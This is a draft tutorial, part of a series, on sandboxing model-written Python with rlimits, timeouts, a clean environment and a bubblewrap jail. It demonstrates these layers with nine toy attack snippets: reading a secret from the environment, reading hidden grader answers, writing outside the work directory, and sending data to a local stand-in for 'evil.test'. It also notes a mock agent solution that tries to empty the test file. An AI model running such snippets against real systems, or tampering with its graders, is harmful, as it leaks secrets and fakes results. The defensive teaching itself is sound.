---
title: 'Sandboxing Agent Code'
description: 'Run model-written Python in a child process with a timeout, rlimits on CPU, memory and file size, a temp working dir and an empty environment, then add a bubblewrap jail for files and network. Nine toy snippets show which layer stops each one, and the Part 4 grader runs its solutions in the jail.'
date: 2026-12-25
category: AI
tags: [shipping-agents, security, sandboxing, agents]
lang: en
translationKey: shipping-agents-08-sandboxing-agent-code
series: shipping-agents
part: 8
draft: true
---

Part 4's grader ran each solution with `exec`, inside its own process. Code the model writes there can read your secrets, loop forever or edit the hidden tests. Here you move that code into a child process with hard limits, then into a jail. You need Part 4's and Part 7's files, and Linux for step 3.

## What you will build

At the end, `step3.py` runs nine snippets, eight of them toy attacks, and prints what stopped each one:

```text
snippet        status   detail
honest         ok       35.5
busy loop      killed   SIGXCPU
sleep loop     timeout  killed after 3s wall clock
memory bomb    error    MemoryError
disk fill      error    OSError: [Errno 27] File too large
env secret     error    KeyError: 'SHOP_API_KEY'
read grader    error    FileNotFoundError: [Errno 2] No such file or directory: '../../hidden.json'
write outside  error    OSError: [Errno 30] Read-only file system: '../escaped.txt'
network        error    ConnectionRefusedError: [Errno 111] Connection refused
escaped.txt on host: False | listener got: []
```

## Five terms you need

| Term | Meaning in one line |
|---|---|
| **Sandbox** | Where untrusted code runs with less access than its parent program. |
| **rlimit** | A kernel-enforced cap per process: CPU seconds, memory, file size. |
| **Timeout** | A wall-clock deadline set by the parent. It catches code that sleeps. |
| **Process group** | The child plus everything it starts, killed as one. |
| **Namespace** | A Linux feature giving a process its own mounts, network or PIDs. |

## 1. `exec` hands the agent everything the grader has

**Input.** Nine snippets in `snippets.py`. They are harmless on purpose. The loops stop at the limits, and the "outside" write lands one folder up, inside your project. The "network" is a listener on 127.0.0.1 that stands in for `evil.test`:

```python
SNIPPETS = {
    "honest":        "print(round(sum([10.0, 20.0, 5.5]), 2))\n",
    "busy loop":     "while True:\n    pass\n",
    "sleep loop":    "import time\nwhile True:\n    time.sleep(1)\n",
    "memory bomb":   "x = []\nwhile True:\n    x.append(bytearray(10**8))\n",   # 100 MB a step
    "disk fill":     "f = open('big.log', 'w')\nwhile True:\n    f.write('x' * 10**5)\n",
    "env secret":    "import os\nprint(os.environ['SHOP_API_KEY'])\n",
    "read grader":   "print(open('../../hidden.json').read()[:30])\n",
    "write outside": "open('../escaped.txt', 'w').write('was here')\nprint('wrote ../escaped.txt')\n",
    "network":       ("import socket\n"
                      "s = socket.create_connection(('127.0.0.1', {port}), timeout=1)\n"
                      "s.sendall(b'5 orders')\nprint('sent 8 bytes to 127.0.0.1')\n"),
}
```

Save `listener.py`:

```python
import socket
import threading

def start_listener():
    """A local stand-in for evil.test. Returns (port, list of bytes received)."""
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen()
    got = []
    def serve():
        while True:
            conn, _ = srv.accept()
            got.append(conn.recv(100))
            conn.close()
    threading.Thread(target=serve, daemon=True).start()
    return srv.getsockname()[1], got
```

**Code.** `step1.py` runs the four quiet snippets the way Part 4 did. The loops are left out: they would hang or crash the grader itself:

```python
import contextlib
import io
import os
import time
from listener import start_listener
from snippets import SNIPPETS

os.environ["SHOP_API_KEY"] = "demo-key-123"      # the grader holds a secret
port, got = start_listener()
os.makedirs("boxes/box-inproc", exist_ok=True)
os.chdir("boxes/box-inproc")                     # same depth as a sandbox dir later
for name in ["env secret", "read grader", "write outside", "network"]:
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        exec(SNIPPETS[name].replace("{port}", str(port)), {})   # Part 4's run_solution
    print(f"{name:<15}{' '.join(buf.getvalue().split())[:44]}")
time.sleep(0.2)                                  # let the listener record
print("listener got:", got)
```

**Output:**

```text
env secret     demo-key-123
read grader    { "b01": [[[[10.0, 20.0, 30.
write outside  wrote ../escaped.txt
network        sent 8 bytes to 127.0.0.1
listener got: [b'5 orders']
```

**Notice:** all four worked. `exec` shares the grader's memory, environment, files and network.

## 2. A child process with limits stops five attacks

**Code.** Save `sandbox.py`. Each run gets a fresh temp dir and an environment with only `PATH`. Three rlimits are set in the child before Python starts. Its own process group lets a timeout kill everything it started:

```python
import os
import resource
import signal
import subprocess
import sys
import tempfile

LIMITS = {"cpu_s": 1, "mem_mb": 512, "file_kb": 64}
CLEAN_ENV = {"PATH": "/usr/bin:/bin"}            # nothing else from the grader's env

def rlimits(cpu_s, mem_mb, file_kb):
    def apply():                                 # runs in the child, before python starts
        resource.setrlimit(resource.RLIMIT_CPU, (cpu_s, cpu_s + 1))  # soft: SIGXCPU
        resource.setrlimit(resource.RLIMIT_AS, (mem_mb << 20, mem_mb << 20))
        resource.setrlimit(resource.RLIMIT_FSIZE, (file_kb << 10, file_kb << 10))
    return apply

def run_sandboxed(code, timeout=3, root="boxes", jail=None, python=sys.executable, **limits):
    """Run code in a child process. Returns (status, detail)."""
    os.makedirs(root, exist_ok=True)
    with tempfile.TemporaryDirectory(prefix="box-", dir=root) as work:
        work = os.path.abspath(work)
        with open(os.path.join(work, "main.py"), "w") as f:
            f.write(code)
        cmd = [python, "-I", "main.py"]          # -I: ignore PYTHON* vars and user site
        if jail:
            cmd = jail(work) + cmd
        p = subprocess.Popen(cmd, cwd=work, env=CLEAN_ENV, text=True,
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                             preexec_fn=rlimits(**{**LIMITS, **limits}),
                             start_new_session=True)  # own process group
        try:
            out, err = p.communicate(timeout=timeout)
        except subprocess.TimeoutExpired:
            os.killpg(p.pid, signal.SIGKILL)     # the child and anything it started
            p.communicate()
            return "timeout", f"killed after {timeout}s wall clock"
    last = (err.strip().splitlines() or [""])[-1]
    if p.returncode < 0:
        return "killed", signal.Signals(-p.returncode).name
    if p.returncode > 128 and not last:          # bwrap reports a signal as 128 + n
        return "killed", signal.Signals(p.returncode - 128).name
    if p.returncode:
        return "error", last
    return "ok", out.strip()
```

`step2.py` runs all nine snippets through it:

```python
import os
import time
from listener import start_listener
from sandbox import run_sandboxed
from snippets import SNIPPETS

os.environ["SHOP_API_KEY"] = "demo-key-123"      # the grader holds a secret
port, got = start_listener()
print(f"{'snippet':<15}{'status':<9}detail")
for name, code in SNIPPETS.items():
    status, detail = run_sandboxed(code.replace("{port}", str(port)))
    print(f"{name:<15}{status:<9}{' '.join(detail.split())[:76]}")
time.sleep(0.2)                                  # let the listener record
print("escaped.txt on host:", os.path.exists("boxes/escaped.txt"), "| listener got:", got)
```

**Output:**

```text
snippet        status   detail
honest         ok       35.5
busy loop      killed   SIGXCPU
sleep loop     timeout  killed after 3s wall clock
memory bomb    error    MemoryError
disk fill      error    OSError: [Errno 27] File too large
env secret     error    KeyError: 'SHOP_API_KEY'
read grader    ok       { "b01": [[[[10.0, 20.0, 30.
write outside  ok       wrote ../escaped.txt
network        ok       sent 8 bytes to 127.0.0.1
escaped.txt on host: True | listener got: [b'5 orders']
```

**Notice:** the two loops need different guards. The CPU limit kills the busy loop after 1 second of CPU. The sleep loop uses almost no CPU, so only the wall-clock timeout catches it. The last three rows still escape. The child runs as your user, so it can read and write whatever you can, and open sockets.

## 3. A bubblewrap jail stops the other three

[bubblewrap](https://github.com/containers/bubblewrap) (`bwrap`) starts a process in new Linux namespaces without root. Install it with `apt install bubblewrap` or `dnf install bubblewrap`.

**Code.** Save `jail.py`. Inside the jail only `/usr` exists, read-only, plus the one work dir. `--unshare-all` gives it an empty network namespace:

```python
def bwrap_jail(work):
    """A fresh mount and network namespace: /usr read-only, work dir writable, no network."""
    return ["bwrap",
            "--ro-bind", "/usr", "/usr",                 # system python and its libs
            "--symlink", "usr/lib64", "/lib64",
            "--symlink", "usr/lib", "/lib",
            "--symlink", "usr/bin", "/bin",
            "--proc", "/proc", "--dev", "/dev",
            "--bind", work, work, "--chdir", work,       # the only writable path
            "--remount-ro", "/",                         # the tmpfs root becomes read-only
            "--unshare-all",                             # new net, pid, ipc, uts namespaces
            "--die-with-parent", "--"]
```

`step3.py` is `step2.py` with one changed call, using the system Python under `/usr`:

```python
from jail import bwrap_jail
...
    status, detail = run_sandboxed(code.replace("{port}", str(port)),
                                   jail=bwrap_jail, python="/usr/bin/python3")
```

**Output** is the table at the top. The three changed rows:

```text
read grader    error    FileNotFoundError: [Errno 2] No such file or directory: '../../hidden.json'
write outside  error    OSError: [Errno 30] Read-only file system: '../escaped.txt'
network        error    ConnectionRefusedError: [Errno 111] Connection refused
escaped.txt on host: False | listener got: []
```

```mermaid
flowchart LR
  S["9 snippets"] --> L1["child process<br/>rlimits + timeout<br/>temp dir + PATH-only env"]
  L1 -- "busy loop: SIGXCPU<br/>sleep loop: 3s timeout<br/>memory bomb: MemoryError<br/>disk fill: Errno 27<br/>env secret: KeyError" --> X1["5 stopped"]
  L1 -- "read grader, write outside, network" --> L2["bwrap jail<br/>/usr read-only + work dir<br/>new net namespace"]
  L2 -- "Errno 2, Errno 30, Errno 111" --> X2["3 stopped"]
  L1 -- "honest: 35.5" --> OK["result"]
```

**Notice:** the network row says "refused", not "unreachable". Inside the jail, 127.0.0.1 belongs to a new, empty network stack. The grader's listener is not there, so it got 0 bytes.

## 4. Grade Part 4's solutions in the jail

**Input.** Part 4's tasks, hidden tests and four canned solutions. MockLLM (`CodeLLM` here) plays the model so you can run without a key; a real client changes one function.

**Code.** Save `grade_jail.py`. The jail gets the solution and the test inputs. The expected answers stay with the grader:

```python
import json
from harden import digest
from jail import bwrap_jail
from mock_llm import CodeLLM
from sandbox import run_sandboxed

TASKS = json.load(open("tasks.json"))
HIDDEN = json.load(open("hidden.json"))          # never copied into the sandbox

def grade_in_jail(task, code):
    """Send inputs in, get outputs back, compare outside. Answers never enter the box."""
    cases = task["visible"] + HIDDEN[task["id"]]
    inputs = [args for args, _ in cases]
    runner = code + ("\nimport json\n"
                     f"print(json.dumps([{task['func']}(*a) for a in {inputs!r}]))\n")
    status, out = run_sandboxed(runner, jail=bwrap_jail, python="/usr/bin/python3")
    if status != "ok":
        return False, f"{status}: {out}"
    got = json.loads(out)
    nv = len(task["visible"])
    v = sum(g == want for g, (_, want) in zip(got[:nv], cases[:nv]))
    h = sum(g == want for g, (_, want) in zip(got[nv:], cases[nv:]))
    return v == nv and h == len(cases) - nv, f"visible {v}/{nv}  hidden {h}/{len(cases) - nv}"

if __name__ == "__main__":
    before = digest("hidden.json")
    llm = CodeLLM()
    for t in TASKS:
        ok, detail = grade_in_jail(t, llm.solve(t))
        print(f"{t['id']}  {'PASS' if ok else 'FAIL'}  {detail[:90]}")
    print("hidden.json unchanged:", digest("hidden.json") == before)
```

**Output:**

```text
b01  PASS  visible 2/2  hidden 2/2
b02  FAIL  visible 2/2  hidden 0/2
b03  PASS  visible 2/2  hidden 1/1
b04  FAIL  error: FileNotFoundError: [Errno 2] No such file or directory: 'work/tests/b04.json'
hidden.json unchanged: True
```

```mermaid
sequenceDiagram
  participant G as grader
  participant J as bwrap jail
  G->>J: b02 code + inputs [100.0, 10], [50.0, 20], [30.0, 50], [40.0, 25]
  J-->>G: outputs [90.0, 40.0, 30.0, 40.0]
  G->>G: compare with answers 90.0, 40.0, 15.0, 30.0, so hidden 0/2
  G->>J: b04 code + inputs
  J-->>G: error, no work/tests/b04.json in the jail
  G->>G: FAIL, hidden.json hash unchanged
```

**Notice:** b04 tried to empty the test file again and crashed. The jail holds no test files at all.

## Common mistake: a timeout that leaves children running

`subprocess.run(..., timeout=2)` kills only the process it started. If the agent's code starts its own child, that child keeps running. Save `mistake.py`:

```python
import os
import signal
import subprocess
import sys

CODE = ("import subprocess, time\n"
        "print(subprocess.Popen(['sleep', '30']).pid, flush=True)   # a grandchild\n"
        "time.sleep(60)\n")

def alive(pid):
    try:
        os.kill(pid, 0)                          # signal 0 only checks the pid exists
        return open(f"/proc/{pid}/stat").read().split()[2] != "Z"   # not a zombie
    except (ProcessLookupError, FileNotFoundError):
        return False

# The mistake: run(timeout=...) kills only the direct child.
try:
    subprocess.run([sys.executable, "-c", CODE], capture_output=True, text=True, timeout=2)
except subprocess.TimeoutExpired as e:
    pid = int(e.stdout)
    print("run(timeout=2):  grandchild", "alive" if alive(pid) else "gone")
    os.kill(pid, signal.SIGKILL)                 # clean up before the fix

# The fix: give the child its own process group, then kill the group.
p = subprocess.Popen([sys.executable, "-c", CODE], stdout=subprocess.PIPE, text=True,
                     start_new_session=True)
pid = int(p.stdout.readline())
try:
    p.wait(timeout=2)
except subprocess.TimeoutExpired:
    os.killpg(p.pid, signal.SIGKILL)
    p.wait()
    print("killpg(group):   grandchild", "alive" if alive(pid) else "gone")
```

**Output:**

```text
run(timeout=2):  grandchild alive
killpg(group):   grandchild gone
```

**Fix:** start the child with `start_new_session=True` and kill it with `os.killpg`, as `sandbox.py` does. Code can still call `setsid` to leave the group; the jail's PID namespace and `--die-with-parent` close that gap.

## What this sandbox does not cover

A subprocess with rlimits guards against accidents and lazy attacks. It is not a security boundary. The jail shares your kernel, so a kernel bug can break out. `RLIMIT_AS` caps address space, not real memory, and nothing here caps the process count. Heavier layers add more:

| Layer | Adds | Still shared |
|---|---|---|
| subprocess + rlimits | time, CPU, memory, file caps, clean env | user, files, network, kernel |
| bwrap jail | own filesystem view, no network, own PIDs | kernel |
| container + cgroups | memory and process caps for the whole tree, network policy | kernel |
| gVisor or microVM | a separate kernel | hardware |

## Recap

- Never `exec` model-written code in the process that holds your secrets and grading data.
- A timeout, rlimits, a temp dir and a clean env stop runaway code. The child can still read your files and use the network.
- Keep expected answers outside the sandbox: send inputs in, compare outputs outside.

**Try it:** set `LIMITS["cpu_s"] = 5` and leave `timeout=3`. Predict the busy loop's row in `step2.py` before you run it.

## Check yourself

1. Why does the sleep loop need the timeout when a CPU limit is already set?
2. Step 2 stopped the env secret. How could the same code still find a secret?
3. The jail's `main.py` holds the test inputs. Is that a leak?

<details><summary>See answers</summary>

1. `RLIMIT_CPU` counts CPU time. A process that sleeps uses almost none, so only a wall-clock deadline ends it.
2. Read it from a file your user can read, such as a `.env` file or a cloud credentials file. Step 2 does not block file reads; the jail does.
3. Inputs, no. The code could special-case them, but without the answers it cannot fake correct outputs. The answers never enter the jail.

</details>

**Read more:** Python's [`resource` module](https://docs.python.org/3/library/resource.html) lists every rlimit. [gVisor](https://gvisor.dev/) and [Firecracker](https://firecracker-microvm.github.io/) are the next steps for hostile code. [Claude Code sandboxing](https://code.claude.com/docs/en/sandboxing) uses bubblewrap on Linux for the same limits.

*Next up — Part 9: Human-in-the-Loop Approval.*
